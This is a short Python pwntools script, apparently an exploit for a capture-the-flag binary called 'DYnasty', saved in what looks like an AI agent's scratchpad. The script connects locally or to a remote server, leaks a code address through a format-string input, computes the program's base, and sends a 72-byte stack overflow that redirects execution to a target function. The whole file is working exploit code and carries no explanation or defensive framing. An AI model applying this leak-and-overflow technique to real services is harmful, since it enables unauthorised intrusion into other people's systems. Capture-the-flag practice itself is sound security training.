#!/usr/bin/env python3
from pwn import *
import sys
context.arch='amd64'; context.log_level='info'

if '--remote' in sys.argv:
    p = remote('34.14.161.157', 5000)
else:
    p = process("/tmp/claude-1000/s/099235170510/scratchpad/DYnasty",
                stdin=PTY, stdout=PTY)

MAIN_OFF=0x120c; PF_OFF=0x1169; RET_OFF=0x1202

p.recvuntil(b'Enter input: ')
p.sendline(b'%15$p')
leak=int(p.recvline().strip(),16)
base=leak-MAIN_OFF
log.success('leak=%#x  base=%#x', leak, base)
assert base & 0xfff==0

pf=base+PF_OFF; ret=base+RET_OFF
p.recvuntil(b'Enter input again: ')
p.sendline(b'A'*72 + p64(ret) + p64(pf))

data=p.recvall(timeout=3)
print(data.decode(errors='replace'))
